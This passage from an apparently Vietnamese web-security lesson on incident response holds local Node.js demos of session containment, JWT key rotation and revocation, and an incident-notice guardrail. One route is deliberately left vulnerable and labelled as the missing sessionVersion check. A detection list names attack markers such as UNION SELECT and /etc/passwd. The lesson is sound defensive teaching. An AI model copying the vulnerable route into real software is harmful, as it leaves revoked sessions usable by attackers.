  const snapshot = captureEvidenceSnapshot('INC-2026-1130-01');
  console.log('Snapshot manifest:', JSON.stringify(snapshot));
  console.log('Integrity check (untampered):', verifyEvidenceIntegrity(rawBundle, snapshot.sha256));
  const tamperedBundle = rawBundle.replace('198.51.100.66', '127.0.0.1');
  console.log('Integrity check (if attacker edits IP):', verifyEvidenceIntegrity(tamperedBundle, snapshot.sha256));

  console.log('&#92;n=== PHASE 3: Apply surgical containment (no blind restart) ===');
  blockedIps.add('198.51.100.66');
  USERS['u-victim'].locked = true;
  USERS['u-victim'].sessionVersion += 1;
  SESSIONS.delete('sess-victim-stolen');
  featureFlags.invoiceExportEnabled = false;
  console.log('Containment applied: ipBlocked=198.51.100.66, userLocked=u-victim, invoiceExportEnabled=false');

  console.log('&#92;n=== PHASE 4: Verify AFTER containment ===');
  const a1 = await callApi('/api/invoices/export', { ip: '198.51.100.66', token: 'sess-victim-stolen' });
  console.log('Attacker same IP -&gt;', a1.status, JSON.stringify(a1.body));
  const a2 = await callApi('/api/profile', { ip: '198.51.100.99', token: 'sess-victim-stolen' });
  console.log('Attacker rotates IP with stolen session -&gt;', a2.status, JSON.stringify(a2.body));
  const a2b = await callApi('/api/profile', { ip: '198.51.100.99', token: 'sess-victim-second-device' });
  console.log('Attacker tries second unrevoked device session -&gt;', a2b.status, JSON.stringify(a2b.body));
  const a3 = await callApi('/api/invoices/export', { ip: '203.0.113.20', token: 'sess-normal-legit' });
  console.log('Normal user on paused export route -&gt;', a3.status, JSON.stringify(a3.body));
  const a4 = await callApi('/api/profile', { ip: '203.0.113.20', token: 'sess-normal-legit' });
  console.log('Normal user on healthy profile route -&gt;', a4.status, JSON.stringify(a4.body));
}

server.listen(PORT, '127.0.0.1', async () =&gt; {
  try {
    await runSimulation();
  } finally {
    server.close();
  }
});</code></pre>
<div class="out">=== PHASE 1: Active incident BEFORE containment ===
Attacker export (198.51.100.66) -&gt; 200 {"ok":true,"exportedRows":250}
Normal user profile (203.0.113.20) -&gt; 200 {"ok":true,"email":"minh@labflow.demo"}

=== PHASE 2: Preserve evidence snapshot BEFORE changing state ===
Snapshot manifest: {"incidentId":"INC-2026-1130-01","capturedAt":"2026-11-30T02:15:00.000Z","recordCount":2,"sha256":"ee922b7a0002b874ff764925853427acff146969ccdb67884e8f0e787cea0b82","firstSeq":1,"lastSeq":2}
Integrity check (untampered): true
Integrity check (if attacker edits IP): false

=== PHASE 3: Apply surgical containment (no blind restart) ===
Containment applied: ipBlocked=198.51.100.66, userLocked=u-victim, invoiceExportEnabled=false

=== PHASE 4: Verify AFTER containment ===
Attacker same IP -&gt; 403 {"error":"IP_BLOCKED_CONTAINMENT"}
Attacker rotates IP with stolen session -&gt; 401 {"error":"SESSION_INVALID_OR_REVOKED"}
Attacker tries second unrevoked device session -&gt; 401 {"error":"ACCOUNT_CONTAINED_OR_REVOKED"}
Normal user on paused export route -&gt; 503 {"error":"FEATURE_DISABLED_CONTAINMENT"}
Normal user on healthy profile route -&gt; 200 {"ok":true,"email":"minh@labflow.demo"}</div>

<p>Đọc kỹ năm dòng <code>Attacker</code> / <code>Normal user</code> trong <code>PHASE 4</code>: mặc dù ta chỉ xoá lẻ phiên <code>sess-victim-stolen</code>, còn kẻ tấn công đã đổi sang IP mới (<code>198.51.100.99</code>) và lôi ra một phiên <em>thứ hai</em> chưa bị xoá (<code>sess-victim-second-device</code>), việc khoá tài khoản kết hợp tăng <code>sessionVersion</code> vẫn chặn đứng bằng <code>401 ACCOUNT_CONTAINED_OR_REVOKED</code>. Trong khi đó, người dùng bình thường <code>minh@labflow.demo</code> vẫn gọi <code>/api/profile</code> nhận <code>200 OK</code> không hề bị gián đoạn.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — hoảng loạn gõ ngay <code>docker compose down -v</code> hoặc khởi động lại VPS ở phút đầu tiên.</strong> Huỷ container trước khi chụp <code>docker logs</code>, <code>docker diff</code> và danh sách kết nối đang mở sẽ xoá sạch bằng chứng cho biết kẻ xấu vào từ đâu và đã chạm vào dữ liệu của ai. Nếu lỡ gõ thêm cờ <code>-v</code> bạn còn xoá luôn dữ liệu volume cục bộ, trong khi khoá API lộ, mật khẩu yếu và lỗ hổng code vẫn nguyên xi ngay giây container bật lại. Hãy thuộc lòng thứ tự: <strong>Chụp bằng chứng &rarr; Cách ly &rarr; Xoay khoá &amp; Vá &rarr; Khôi phục.</strong></p></div>

<h3>4. Xoay khoá (Key Rotation) và thu hồi phiên: vì sao sửa .env thôi là chưa đủ (Demo 2)</h3>
<p>Hãy liên tưởng <strong>key rotation (xoay khoá)</strong> như việc <strong>thay ổ khoá nhà sau khi làm rơi chùm chìa</strong>. Nếu bạn chỉ đổi ổ khoá cửa chính (đổi mật khẩu PostgreSQL) mà quên đổi mã cửa cuốn nhà xe (khoá API Cloudflare R2 / Stripe) và quên đuổi người đã lẻn sẵn vào phòng khách (JWT chưa hết hạn và refresh token sống 30 ngày), thì kẻ trộm vẫn ung dung ngồi trong nhà bạn.</p>
<p>Là lập trình viên backend, bạn phải phân biệt rạch ròi <strong>hai chế độ xoay khoá</strong> và biết chính xác khi nào dùng chế độ nào:</p>
<ul>
<li><strong>Xoay khoá không gián đoạn bằng hai khoá song song (Zero-downtime dual-key rotation với <code>kid</code> — Key ID / mã định danh khoá):</strong> Dùng khi xoay khoá định kỳ theo lịch hoặc phòng ngừa khi <em>chưa có dấu hiệu lộ</em>. Mỗi token ký ra đều mang một mã <code>kid</code> công khai nhỏ trong phần đầu (ví dụ <code>kid: "k1"</code> hay <code>kid: "k2"</code>). Bước 1: nạp khoá mới <code>k2</code> vào tập khoá xác minh bên cạnh <code>k1</code>. Bước 2: chuyển sang ký token mới bằng <code>k2</code> trong khi vẫn chấp nhận xác minh token <code>k1</code> đang còn hạn. Bước 3: chờ qua hết thời hạn tối đa của token cũ rồi mới gỡ bỏ <code>k1</code>. Người dùng thật không bị văng đăng xuất một lần nào.</li>
<li><strong>Thu hồi khẩn cấp (Emergency revocation — khi khoá hoặc phiên ĐÃ NGHI LỘ):</strong> Tuyệt đối không chờ cửa sổ chuyển tiếp khi kẻ xấu có thể đang giữ <code>k1</code>! Xoá ngay <code>k1</code> khỏi tập khoá xác minh (hoặc tăng <code>sessionVersion</code> trong PostgreSQL/Redis, xoá toàn bộ refresh token). Đúng là người dùng thật sẽ phải đăng nhập lại một lần — nhưng 10 giây bất tiện đó rẻ hơn vô cùng so với việc để kẻ xấu tự ký token admin suốt 24 giờ tiếp theo.</li>
</ul>

<p>Khi gặp sự cố rò rỉ nghiêm trọng (như lỡ đẩy <code>.env</code> lên GitHub — xem <a href="/courses/web-security/learn?lessonSlug=sec-7-2-git">Bài 7.2</a> — hoặc nghi VPS bị xâm nhập), hãy xoay khoá theo đúng thứ tự ưu tiên dựa trên <strong>Secret Inventory (danh mục bí mật)</strong> đã lập sẵn:</p>
<table>
<thead>
<tr><th>Ưu tiên</th><th>Nhóm bí mật</th><th>Cần xoay &amp; kiểm chứng những gì</th></tr>
</thead>
<tbody>
<tr><td>1 (Ngay lập tức)</td><td>Xác thực &amp; Ký phiên</td><td>Xoay <code>JWT_SECRET</code> / <code>COOKIE_SECRET</code>, gỡ ngay <code>kid</code> bị lộ, tăng <code>sessionVersion</code> hoặc xoá phiên Redis, thu hồi mọi refresh token.</td></tr>
<tr><td>2 (Ngay lập tức)</td><td>CSDL &amp; Bộ nhớ đệm</td><td>Tạo tài khoản/mật khẩu PostgreSQL mới (hoặc đổi mật khẩu), cập nhật <code>DATABASE_URL</code>, xoay Redis <code>requirepass</code>, khởi động lại container app và ngắt các kết nối CSDL cũ (<code>pg_terminate_backend</code>).</td></tr>
<tr><td>3 (Trong 15 phút)</td><td>API Đám mây, Lưu trữ &amp; Thanh toán</td><td>Xoay khoá Cloudflare R2 / AWS S3, khoá Stripe / VNPay / MoMo, khoá gửi email SMTP/Resend và Webhook Signing Secret (khoá ký webhook).</td></tr>
<tr><td>4 (Trong 30 phút)</td><td>Git, CI/CD &amp; SSH</td><td>Thu hồi GitHub Personal Access Token (PAT), SSH deploy key, rà <code>~/.ssh/authorized_keys</code> trên VPS xoá khoá lạ và xoay bí mật trên GitHub Actions (<a href="/courses/web-security/learn?lessonSlug=sec-7-3-docker-ci">Bài 7.3</a>).</td></tr>
<tr><td>5 (Trong 1 giờ)</td><td>Tài khoản quản trị &amp; OAuth</td><td>Đặt lại mật khẩu + mã khôi phục MFA cho Cloudflare DNS, nhà cung cấp VPS, tổ chức GitHub và OAuth Client Secret (đăng nhập Google/GitHub).</td></tr>
</tbody>
</table>

<p>Ghi chú nhanh cú pháp JavaScript / <code>node:crypto</code> trước khi đọc Demo 2: <code>Buffer.from(str, 'base64url')</code> mã hoá/giải mã Base64 an toàn URL dùng trong JWT; <code>crypto.createHmac('sha256', secret).update(data).digest()</code> tính chữ ký HMAC-SHA256; còn <code>crypto.timingSafeEqual(actual, expected)</code> so sánh chữ ký trong thời gian hằng số để không làm lộ bí mật qua độ trễ phản hồi (luôn kiểm <code>actual.length === expected.length</code> trước, nếu khác độ dài <code>timingSafeEqual</code> sẽ ném lỗi <code>RangeError</code>).</p>
<p>Demo 2 dựng máy chủ cục bộ thật trên <code>127.0.0.1:18595</code>, tái hiện đúng lỗi thu hồi phiên hỏng từ sự cố dự án sinh viên thật (<code>/api/broken/me</code> bỏ quên kiểm <code>sessionVersion</code>), kiểm chứng bản vá (<code>/api/safe/me</code> trả <code>401 SESSION_REVOKED</code>), trình diễn xoay khoá hai chìa không gián đoạn (<code>k1 &rarr; k2</code>), và cuối cùng thu hồi khẩn cấp khi <code>k1</code> bị lộ:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-9-3-ung-pho/02-key-rotation-and-revocation.mjs</span>
<span class="tok-comment">// Demo cục bộ trên 127.0.0.1:18595 — so sánh thu hồi sessionVersion hỏng vs đúng,</span>
<span class="tok-comment">// xoay khoá hai chìa không gián đoạn (kid: k1 -&gt; k2) và thu hồi khoá khẩn cấp.</span>
import http from 'node:http';
import crypto from 'node:crypto';

const PORT = 18595;

<span class="tok-comment">// Vòng khoá: activeKid dùng để ký token mới; verifyKeys chứa các khoá được phép xác minh</span>
let activeKid = 'k1';
const verifyKeys = new Map([
  ['k1', 'demo-signing-secret-k1-initial-9f3a'],
]);

<span class="tok-comment">// Bảng user CSDL giả lập</span>
const DB_USERS = {
  'u-101': { email: 'an@labflow.demo', sessionVersion: 1 },
  'u-102': { email: 'binh@labflow.demo', sessionVersion: 1 },
};

function b64urlEncode(obj) {
  return Buffer.from(JSON.stringify(obj), 'utf8').toString('base64url');
}

function b64urlDecode(str) {
  return JSON.parse(Buffer.from(str, 'base64url').toString('utf8'));
}

function signToken(payload, kid = activeKid) {
  const secret = verifyKeys.get(kid);
  if (!secret) throw new Error(&#96;Unknown signing key: &#36;{kid}&#96;);
  const headerPart = b64urlEncode({ alg: 'HS256', typ: 'JWT', kid });
  const payloadPart = b64urlEncode(payload);
  const data = &#96;&#36;{headerPart}.&#36;{payloadPart}&#96;;
  const sig = crypto.createHmac('sha256', secret).update(data).digest('base64url');
  return &#96;&#36;{data}.&#36;{sig}&#96;;
}

function verifyToken(token) {
  const parts = String(token || '').split('.');
  if (parts.length !== 3) return { ok: false, error: 'MALFORMED_TOKEN' };
  const [headerPart, payloadPart, sigPart] = parts;

  let header;
  let payload;
  try {
    header = b64urlDecode(headerPart);
    payload = b64urlDecode(payloadPart);
  } catch {
    return { ok: false, error: 'INVALID_JSON' };
  }

  if (header.alg !== 'HS256') return { ok: false, error: 'UNSUPPORTED_ALG' };
  const secret = verifyKeys.get(header.kid);
  if (!secret) return { ok: false, error: 'KEY_REVOKED_OR_UNKNOWN' };

  const expected = crypto.createHmac('sha256', secret).update(&#96;&#36;{headerPart}.&#36;{payloadPart}&#96;).digest();
  const actual = Buffer.from(sigPart, 'base64url');
  if (actual.length !== expected.length || !crypto.timingSafeEqual(actual, expected)) {
    return { ok: false, error: 'BAD_SIGNATURE' };
  }

  return { ok: true, header, payload };
}

const server = http.createServer((req, res) =&gt; {
  const url = new URL(req.url, 'http://127.0.0.1');
  const auth = req.headers.authorization || '';
  const token = auth.startsWith('Bearer ') ? auth.slice(7) : '';

  const verified = verifyToken(token);
  if (!verified.ok) {
    res.writeHead(401, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({ error: verified.error }));
  }

  const user = DB_USERS[verified.payload.sub];
  if (!user) {
    res.writeHead(401, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({ error: 'USER_NOT_FOUND' }));
  }

  <span class="tok-comment">// LỖ HỔNG: quên so payload.sv với DB_USERS[sub].sessionVersion</span>
  if (url.pathname === '/api/broken/me') {
    res.writeHead(200, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({
      mode: 'BROKEN',
      email: user.email,
      tokenSv: verified.payload.sv,
      dbSv: user.sessionVersion,
      kid: verified.header.kid,
    }));
  }

  <span class="tok-comment">// AN TOÀN: luôn bắt buộc kiểm sessionVersion trên mọi request đã xác thực</span>
  if (url.pathname === '/api/safe/me') {
    if (verified.payload.sv !== user.sessionVersion) {
      res.writeHead(401, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({
        error: 'SESSION_REVOKED',
        tokenSv: verified.payload.sv,
        dbSv: user.sessionVersion,
      }));
    }
    res.writeHead(200, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({
      mode: 'SAFE',
      email: user.email,
      tokenSv: verified.payload.sv,
      kid: verified.header.kid,
    }));
  }

  res.writeHead(404, { 'content-type': 'application/json' });
  res.end(JSON.stringify({ error: 'NOT_FOUND' }));
});

async function callMe(path, token) {
  const res = await fetch(&#96;http://127.0.0.1:&#36;{PORT}&#36;{path}&#96;, {
    headers: { authorization: &#96;Bearer &#36;{token}&#96; },
  });
  return { status: res.status, body: await res.json() };
}

async function runSimulation() {
  const stolenTokenU101 = signToken({ sub: 'u-101', sv: 1 }, 'k1');
  const existingTokenU102 = signToken({ sub: 'u-102', sv: 1 }, 'k1');

  console.log('=== STAGE 1: User u-101 changes password (sessionVersion 1 -&gt; 2) ===');
  DB_USERS['u-101'].sessionVersion = 2;
  const freshTokenU101 = signToken({ sub: 'u-101', sv: 2 }, 'k1');

  const brokenRes = await callMe('/api/broken/me', stolenTokenU101);
  console.log('BROKEN route with stolen sv=1 token -&gt;', brokenRes.status, JSON.stringify(brokenRes.body));

  const safeStolen = await callMe('/api/safe/me', stolenTokenU101);
  console.log('SAFE route with stolen sv=1 token   -&gt;', safeStolen.status, JSON.stringify(safeStolen.body));

  const safeFresh = await callMe('/api/safe/me', freshTokenU101);
  console.log('SAFE route with fresh sv=2 token    -&gt;', safeFresh.status, JSON.stringify(safeFresh.body));

  console.log('&#92;n=== STAGE 2: Planned zero-downtime dual-key rotation (add k2, keep k1) ===');
  verifyKeys.set('k2', 'demo-signing-secret-k2-rotated-7c1e');
  activeKid = 'k2';
  const newK2TokenU101 = signToken({ sub: 'u-101', sv: 2 }, activeKid);

  const dualOld = await callMe('/api/safe/me', existingTokenU102);
  console.log('Existing user (k1) during transition -&gt;', dualOld.status, JSON.stringify(dualOld.body));

  const dualNew = await callMe('/api/safe/me', newK2TokenU101);
  console.log('New login (k2) during transition     -&gt;', dualNew.status, JSON.stringify(dualNew.body));

  console.log('&#92;n=== STAGE 3: Emergency revocation (k1 leaked -&gt; drop k1 immediately) ===');
  verifyKeys.delete('k1');

  const afterDropOld = await callMe('/api/safe/me', existingTokenU102);
  console.log('Token signed with leaked k1          -&gt;', afterDropOld.status, JSON.stringify(afterDropOld.body));

  const afterDropNew = await callMe('/api/safe/me', newK2TokenU101);
  console.log('Token signed with clean k2           -&gt;', afterDropNew.status, JSON.stringify(afterDropNew.body));
}

server.listen(PORT, '127.0.0.1', async () =&gt; {
  try {
    await runSimulation();
  } finally {
    server.close();
  }
});</code></pre>
<div class="out">=== STAGE 1: User u-101 changes password (sessionVersion 1 -&gt; 2) ===
BROKEN route with stolen sv=1 token -&gt; 200 {"mode":"BROKEN","email":"an@labflow.demo","tokenSv":1,"dbSv":2,"kid":"k1"}
SAFE route with stolen sv=1 token   -&gt; 401 {"error":"SESSION_REVOKED","tokenSv":1,"dbSv":2}
SAFE route with fresh sv=2 token    -&gt; 200 {"mode":"SAFE","email":"an@labflow.demo","tokenSv":2,"kid":"k1"}

=== STAGE 2: Planned zero-downtime dual-key rotation (add k2, keep k1) ===
Existing user (k1) during transition -&gt; 200 {"mode":"SAFE","email":"binh@labflow.demo","tokenSv":1,"kid":"k1"}
New login (k2) during transition     -&gt; 200 {"mode":"SAFE","email":"an@labflow.demo","tokenSv":2,"kid":"k2"}

=== STAGE 3: Emergency revocation (k1 leaked -&gt; drop k1 immediately) ===
Token signed with leaked k1          -&gt; 401 {"error":"KEY_REVOKED_OR_UNKNOWN"}
Token signed with clean k2           -&gt; 200 {"mode":"SAFE","email":"an@labflow.demo","tokenSv":2,"kid":"k2"}</div>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — sửa tệp <code>.env</code> hoặc xoay khoá trên GitHub/VPS xong nhưng quên kiểm xem tiến trình đang chạy đã nạp khoá mới chưa (và khoá cũ đã chết thật chưa).</strong> Có hai lỗi kinh điển: (1) Node.js chỉ đọc <code>process.env</code> lúc khởi động, nên sửa tệp <code>.env</code> trên đĩa không có tác dụng gì cho tới khi bạn tạo lại/khởi động lại container (<code>docker compose up -d --force-recreate</code>) — còn nếu khoá bị đóng cứng vào bundle Next.js qua <code>NEXT_PUBLIC_*</code> (<a href="/courses/web-security/learn?lessonSlug=sec-7-4-frontend">Bài 7.4</a>), khởi động lại container cũng không thay đổi được; (2) đổi mật khẩu user PostgreSQL <em>không tự ngắt</em> các kết nối TCP đã mở sẵn trừ khi bạn chủ động ngắt hoặc khởi động lại pool. Luôn tự gọi thử bằng <strong>khoá cũ</strong> thấy trả về <code>401</code>/<code>403</code> rồi mới được ghi nhận "xoay khoá xong"!</p></div>

<h3>5. Thông báo sự cố (Notification &amp; Communication): nói với ai, lúc nào, nói gì để không tự bắn vào chân (Demo 3)</h3>
<p>Hãy liên tưởng việc thông báo sự cố giống như <strong>ban quản lý chung cư xử lý sự cố chập điện hay mất nước</strong>. Nếu họ im bặt giấu nhẹm, cư dân hoảng loạn và tin đồn bùng nổ trên mạng xã hội. Ngược lại, nếu họ bắc loa đọc luôn mã khoá phòng kỹ thuật cho cả khu nghe, kẻ gian sẽ thừa nước đục thả câu. Thông báo tốt là nói đúng sự thật đã kiểm chứng tới đúng đối tượng vào đúng lúc: <em>chuyện gì đã xảy ra, ai bị ảnh hưởng, thứ gì KHÔNG bị ảnh hưởng, đội đã làm gì, và người nhận cần làm gì ngay</em>.</p>

<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Phòng tác chiến nội bộ — War Room (0–15 phút)</div><div class="lz-nsub">Chuyển ngay sang một kênh sự cố riêng tư (không bàn trên nhóm công khai). Chốt một <strong>Incident Commander (người điều phối)</strong> và một <strong>Scribe (người ghi chép)</strong> ghi mọi mốc hành động theo giờ UTC.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Chủ sản phẩm / Quản lý / Khách hàng doanh nghiệp (trong 1 giờ đầu với SEV-1)</div><div class="lz-nsub">Gửi bản cập nhật gọn đúng 3 ý: tác động đã xác nhận tới hiện tại, tình trạng cách ly và mốc cập nhật kế tiếp (ví dụ mỗi 30 hoặc 60 phút) để lãnh đạo nắm tình hình mà không nhắn hỏi dồn làm kỹ sư phân tâm.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Người dùng bị ảnh hưởng (ngay khi chốt được phạm vi thật)</div><div class="lz-nsub">Thông báo sau khi đã chặn chảy máu và kiểm chứng phạm vi. Nêu thẳng trường dữ liệu nào bị lộ (ví dụ email, số điện thoại), trường nào KHÔNG lộ (mật khẩu đã băm, thẻ thanh toán), đội đã khắc phục gì, và người dùng cần làm gì (đăng nhập lại, bật MFA, cảnh giác email lừa đảo).</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Nghĩa vụ pháp lý &amp; cơ quan quản lý</div><div class="lz-nsub">Sự cố lộ dữ liệu cá nhân chịu ràng buộc thời hạn báo cáo rất chặt — chẳng hạn <strong>Điều 33 GDPR</strong> (Liên minh Châu Âu) quy định mốc <strong>72 giờ</strong> để thông báo cơ quan giám sát kể từ khi biết sự cố xâm phạm dữ liệu cá nhân. Tại Việt Nam, <strong>Điều 23 Luật Bảo vệ dữ liệu cá nhân 91/2025/QH15</strong> (hiệu lực từ 01/01/2026) yêu cầu báo cho cơ quan chuyên trách bảo vệ dữ liệu cá nhân chậm nhất <strong>72 giờ kể từ khi phát hiện</strong>, khi vi phạm có thể gây hại tới an ninh, trật tự hoặc tính mạng, sức khoẻ, danh dự, tài sản của người có dữ liệu. Bên xử lý thuê ngoài phải báo kịp thời cho bên kiểm soát; chi tiết ở Nghị định 356/2025/NĐ-CP. Đừng tự đoán mốc luật; hãy báo sớm cho người phụ trách pháp lý/bảo vệ dữ liệu (đọc thêm tại khoá <a href="/courses/privacy-data-law">Privacy &amp; Data Protection Law</a>).</div></div></div>
</div>

<p><strong>Bốn thứ TUYỆT ĐỐI KHÔNG đưa vào thông báo công khai hoặc email gửi người dùng:</strong></p>
<ul>
<li><strong>Bí mật nội bộ, địa chỉ IP nội mạng, stack trace hoặc payload khai thác thô:</strong> Không bao giờ dán <code>10.0.1.24</code>, chuỗi <code>postgres://</code>, JWT hay câu <code>UNION SELECT</code> vào trang trạng thái — kẻ tấn công khác cũng đọc trang đó.</li>
<li><strong>Lời hứa tuyệt đối chưa kiểm chứng:</strong> Không viết <em>"Chúng tôi chắc chắn 100% không có dữ liệu nào bị chạm tới"</em> khi còn chưa rà hết log. Hãy viết trung thực: <em>"Dựa trên log đã rà tới 03:00 UTC, chúng tôi chưa thấy dấu hiệu truy cập vào mục X; cuộc điều tra vẫn đang tiếp tục"</em>.</li>
<li><strong>Đổ lỗi cho một cá nhân hay nạn nhân:</strong> Đổ lỗi công khai cho thực tập sinh hay người dùng vừa phá huỷ văn hoá nội bộ vừa thể hiện sự thiếu chuyên nghiệp.</li>
<li><strong>Nói giảm nói tránh che mất việc cần làm:</strong> Gọi vụ lộ email và số điện thoại là "một trục trặc kỹ thuật nhỏ" mà không cảnh báo người dùng đề phòng lừa đảo (phishing) sẽ đẩy chính người dùng vào rủi ro.</li>
</ul>

<p>Demo 3 chạy bộ phân loại mức độ sự cố và rào chắn kiểm duyệt thông báo công khai ngoại tuyến: phân loại hai tình huống thật (<code>SEV-1</code> lộ dữ liệu 42 tài khoản vs. <code>SEV-3</code> bot quét 404 vô hại), bắt đủ 4 lỗi nguy hiểm trong một bản nháp tồi và phê duyệt bản thông báo người dùng chuẩn mực:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-9-3-ung-pho/03-incident-triage-and-comms.mjs</span>
<span class="tok-comment">// Bộ phân loại mức độ sự cố, định tuyến thông báo và rào chắn chống rò rỉ trong bản nháp công khai.</span>

function classifyIncident(facts) {
  if (facts.dataExfiltrated || facts.activeRootOrDbAccess) {
    return {
      severity: 'SEV-1',
      commanderRequired: true,
      internalWarRoomMinutes: 15,
      userNotificationRequired: facts.affectedUsers &gt; 0,
      legalAndPrivacyReview: facts.piiExposed,
      regulatoryReference: facts.piiExposed
        ? 'Check applicable personal-data breach deadlines (e.g., 72h benchmark under EU GDPR Art. 33 / local privacy law)'
        : 'None',
    };
  }
  if (facts.confirmedVulnExploited || facts.secretLeaked) {
    return {
      severity: 'SEV-2',
      commanderRequired: true,
      internalWarRoomMinutes: 30,
      userNotificationRequired: facts.affectedUsers &gt; 0 &amp;&amp; facts.piiExposed,
      legalAndPrivacyReview: facts.piiExposed,
      regulatoryReference: facts.piiExposed ? 'Assess scope with legal/privacy owner' : 'None',
    };
  }
  return {
    severity: 'SEV-3',
    commanderRequired: false,
    internalWarRoomMinutes: 0,
    userNotificationRequired: false,
    legalAndPrivacyReview: false,
    regulatoryReference: 'Log in daily security digest',
  };
}

<span class="tok-comment">// Rào chắn bắt các lỗi phổ biến trước khi gửi email hoặc đăng trang trạng thái</span>
const UNSAFE_NOTICE_PATTERNS = [
  { rule: 'INTERNAL_HOST_OR_SECRET', re: /(postgres:&#92;/&#92;/|redis:&#92;/&#92;/|sk_live_|eyJ[A-Za-z0-9_-]+&#92;.|10&#92;.&#92;d+&#92;.&#92;d+&#92;.&#92;d+)/i },
  { rule: 'UNVERIFIED_ABSOLUTE_CLAIM', re: /(100%&#92;s*(safe|secure|sure)|guaranteed no data)/i },
  { rule: 'INDIVIDUAL_BLAME', re: /(fault of (junior|intern|dev)|fired the engineer)/i },
  { rule: 'RAW_EXPLOIT_PAYLOAD', re: /(UNION&#92;s+SELECT|&#92;/etc&#92;/passwd|&lt;script&gt;)/i },
];

function validatePublicDraft(text) {
  const violations = [];
  for (const check of UNSAFE_NOTICE_PATTERNS) {
    if (check.re.test(text)) {
      violations.push(check.rule);
    }
  }
  return { approved: violations.length === 0, violations };
}

function buildUserNotice(facts) {
  return [
    &#96;Subject: Security Notice — Unauthorized access to &#36;{facts.exposedFields.join(', ')}&#96;,
    &#96;What happened: Between &#36;{facts.windowUtc}, an unauthorized party used a compromised session to access an export endpoint.&#96;,
    &#96;Affected scope: &#36;{facts.affectedUsers} accounts (&#36;{facts.exposedFields.join(', ')}). NOT affected: &#36;{facts.unaffectedFields.join(', ')}.&#96;,
    &#96;What we did: Blocked the source, revoked active sessions, rotated signing keys, and paused the endpoint pending patch verification.&#96;,
    &#96;What you should do: Sign in again, enable MFA if not active, and change your password elsewhere if reused.&#96;,
    &#96;Contact: security@labflow.demo (Reference: &#36;{facts.incidentId})&#96;,
  ].join('&#92;n');
}

const scenarios = [
  {
    incidentId: 'INC-2026-1130-01',
    title: 'Compromised session exported 42 user records',
    dataExfiltrated: true,
    activeRootOrDbAccess: false,
    confirmedVulnExploited: true,
    secretLeaked: true,
    piiExposed: true,
    affectedUsers: 42,
    windowUtc: '2026-11-30 02:10–02:15 UTC',
    exposedFields: ['email address', 'phone number'],
    unaffectedFields: ['password hashes', 'payment cards'],
  },
  {
    incidentId: 'INC-2026-1130-02',
    title: 'Automated bot scanned /.env and /wp-login.php (all 404/blocked)',
    dataExfiltrated: false,
    activeRootOrDbAccess: false,
    confirmedVulnExploited: false,
    secretLeaked: false,
    piiExposed: false,
    affectedUsers: 0,
    windowUtc: '2026-11-30 04:00–04:05 UTC',
    exposedFields: [],
    unaffectedFields: ['all data'],
  },
];

for (const sc of scenarios) {
  console.log(&#96;=== TRIAGE: &#36;{sc.incidentId} — &#36;{sc.title} ===&#96;);
  console.log(JSON.stringify(classifyIncident(sc), null, 2));
}

console.log('&#92;n=== PUBLIC DRAFT GUARDRAIL CHECK ===');
const badDraft =
  'We are 100% sure our DB at 10.0.1.24 is fine; it was the fault of intern using UNION SELECT.';
console.log('Bad draft check  -&gt;', JSON.stringify(validatePublicDraft(badDraft)));

const goodDraft = buildUserNotice(scenarios[0]);
console.log('Good draft check -&gt;', JSON.stringify(validatePublicDraft(goodDraft)));
console.log('&#92;n--- Approved User Advisory ---');
console.log(goodDraft);</code></pre>
<div class="out">=== TRIAGE: INC-2026-1130-01 — Compromised session exported 42 user records ===
{
  "severity": "SEV-1",
  "commanderRequired": true,
  "internalWarRoomMinutes": 15,
  "userNotificationRequired": true,
  "legalAndPrivacyReview": true,
  "regulatoryReference": "Check applicable personal-data breach deadlines (e.g., 72h benchmark under EU GDPR Art. 33 / local privacy law)"
}
=== TRIAGE: INC-2026-1130-02 — Automated bot scanned /.env and /wp-login.php (all 404/blocked) ===
{
  "severity": "SEV-3",
  "commanderRequired": false,
  "internalWarRoomMinutes": 0,
  "userNotificationRequired": false,
  "legalAndPrivacyReview": false,
  "regulatoryReference": "Log in daily security digest"
}

=== PUBLIC DRAFT GUARDRAIL CHECK ===
Bad draft check  -&gt; {"approved":false,"violations":["INTERNAL_HOST_OR_SECRET","UNVERIFIED_ABSOLUTE_CLAIM","INDIVIDUAL_BLAME","RAW_EXPLOIT_PAYLOAD"]}
Good draft check -&gt; {"approved":true,"violations":[]}

--- Approved User Advisory ---
Subject: Security Notice — Unauthorized access to email address, phone number
What happened: Between 2026-11-30 02:10–02:15 UTC, an unauthorized party used a compromised session to access an export endpoint.
Affected scope: 42 accounts (email address, phone number). NOT affected: password hashes, payment cards.
What we did: Blocked the source, revoked active sessions, rotated signing keys, and paused the endpoint pending patch verification.
What you should do: Sign in again, enable MFA if not active, and change your password elsewhere if reused.
Contact: security@labflow.demo (Reference: INC-2026-1130-01)</div>

<h3>6. Rút kinh nghiệm không đổ lỗi (Blameless Post-Mortem) và biến sự cố thành rào chắn vĩnh viễn (Demo 4)</h3>
<p>Sau khi dập lửa xong và dịch vụ chạy lại êm ái, phần lớn nhóm sinh viên hay startup vội vã thở phào rồi quay ngay sang làm tính năng mới. Làm vậy gần như chắc chắn cùng một kiểu lỗi sẽ lặp lại sau vài tháng. Các đội kỹ thuật bài bản luôn chốt lại bằng buổi <strong>blameless post-mortem (rút kinh nghiệm sau sự cố không đổ lỗi)</strong> trong vòng 48–72 giờ khi ký ức và log còn nóng hổi.</p>
